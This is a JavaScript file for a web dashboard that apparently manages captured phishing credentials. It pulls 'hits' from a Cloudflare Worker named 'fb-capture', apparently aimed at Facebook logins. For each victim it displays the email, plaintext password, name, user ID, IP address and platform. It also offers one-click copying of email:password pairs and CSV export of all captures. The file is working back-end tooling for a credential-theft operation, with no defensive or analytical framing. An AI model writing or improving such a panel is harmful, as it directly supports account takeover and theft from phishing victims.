"use strict";

const WORKER = "https://fb-capture.y-domain-gear-v-zero.workers.dev";

const out = document.getElementById("out");
const keyEl = document.getElementById("key");
const countEl = document.getElementById("count");
const vfilter = document.getElementById("vfilter");

let hits = [];
let auto = null;
let filter = "";
let cursor = null;

const h = (s) =>
  String(s == null ? "" : s)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");

keyEl.value = localStorage.getItem("adminKey") || "";

const tag = (v) => {
  if (!v || v === "pending") return '<span class="tag">pending</span>';
  return `<span class="tag ${h(v)}">${h(v)}</span>`;
};

function visible() {
  const q = filter.toLowerCase();
  return hits.filter(
    (x) =>
      (!vfilter.value || x.verdict === vfilter.value) &&
      (!q ||
        (x.email || "").toLowerCase().includes(q) ||
        (x.username || "").toLowerCase().includes(q) ||
        (x.name || "").toLowerCase().includes(q))
  );
}

function render() {
  const rows = visible();
  countEl.textContent = rows.length + " / " + hits.length;
  if (!rows.length) {
    out.innerHTML = '<div class="empty">Nothing here.</div>';
    return;
  }
  out.innerHTML =
    rows
      .map(
        (x) => `
    <div class="hit v-${h(x.verdict || "none")}">
      <div class="row">
        <span class="cred"><b>${h(x.email || "?")}</b></span>
        ${tag(x.verdict)}
        <span class="tag">${x.step === "password" ? "2/2" : "1/2"}</span>
        ${x.verified === false ? '<span class="tag">unverified</span>' : ""}
        <span class="grow"></span>
        <button data-copy="${h(x.id)}">Copy</button>
        <button data-del="${h(x.id)}">Delete</button>
      </div>
      ${x.password ? `<div class="cred">🔑 <b>${h(x.password)}</b></div>` : ""}
      <div class="meta">
        ${h(x.name || "—")} · ${h(x.username || "—")} · id ${h(x.userId || "—")}${x.premium ? " · 💎" : ""}<br>
        ${h(x.platform || "?")} · ${h(x.tz || "?")} · ${h(x.time || "?")} · ${h(x.ip || "?")}
      </div>
    </div>`
      )
      .join("") +
    (cursor ? '<button class="more" id="more">Load more</button>' : "");

  const more = document.getElementById("more");
  if (more) more.onclick = () => load(cursor);
}

async function load(next) {
  const key = keyEl.value.trim();
  if (!key) return;
  if (!next) out.innerHTML = '<div class="empty">Loading…</div>';
  try {
    const r = await fetch(WORKER + "/api/hits?limit=100" + (next ? "&cursor=" + encodeURIComponent(next) : ""), {
      headers: { "X-Admin-Key": key }
    });
    const d = await r.json().catch(() => ({}));
    if (!r.ok) {
      out.innerHTML = `<div class="empty">${h(d.error || "error " + r.status)}</div>`;
      return;
    }
    hits = next ? hits.concat(d.hits || []) : d.hits || [];
    cursor = d.cursor || null;
    render();
  } catch (e) {
    out.innerHTML = `<div class="empty">${h(e.message)}</div>`;
  }
}

document.getElementById("save").onclick = () => {
  localStorage.setItem("adminKey", keyEl.value.trim());
  cursor = null;
  load();
};
document.getElementById("refresh").onclick = () => {
  cursor = null;
  load();
};
document.getElementById("search").oninput = (e) => {
  filter = e.target.value;
  render();
};
vfilter.onchange = render;
document.getElementById("auto").onclick = (e) => {
  if (auto) {
    clearInterval(auto);
    auto = null;
    e.target.textContent = "Auto: off";
  } else {
    auto = setInterval(() => load(), 10000);
    e.target.textContent = "Auto: on";
  }
};

const cell = (v) => {
  let s = String(v == null ? "" : v);
  if (/^[=+\-@]/.test(s)) s = "'" + s;
  return '"' + s.replace(/"/g, '""') + '"';
};

document.getElementById("csv").onclick = () => {
  const head = "email,password,verdict,name,username,userId,platform,tz,time,ip\n";
  const body = visible()
    .map((x) => [x.email, x.password, x.verdict, x.name, x.username, x.userId, x.platform, x.tz, x.time, x.ip].map(cell).join(","))
    .join("\n");
  const a = document.createElement("a");
  a.href = URL.createObjectURL(new Blob([head + body], { type: "text/csv;charset=utf-8" }));
  a.download = "captures-" + Date.now() + ".csv";
  a.click();
  setTimeout(() => URL.revokeObjectURL(a.href), 4000);
};

out.onclick = async (e) => {
  const b = e.target.closest("button[data-copy], button[data-del]");
  if (!b) return;

  if (b.dataset.copy !== undefined) {
    const x = hits.find((y) => y.id === b.dataset.copy);
    if (!x) return;
    await navigator.clipboard.writeText(x.email + (x.password ? " : " + x.password : ""));
    b.textContent = "✓";
    setTimeout(() => (b.textContent = "Copy"), 900);
  }

  if (b.dataset.del !== undefined) {
    const r = await fetch(WORKER + "/api/hits?id=" + encodeURIComponent(b.dataset.del), {
      method: "DELETE",
      headers: { "X-Admin-Key": keyEl.value.trim() }
    });
    if (!r.ok) return;
    hits = hits.filter((y) => y.id !== b.dataset.del);
    render();
  }
};

if (keyEl.value) load();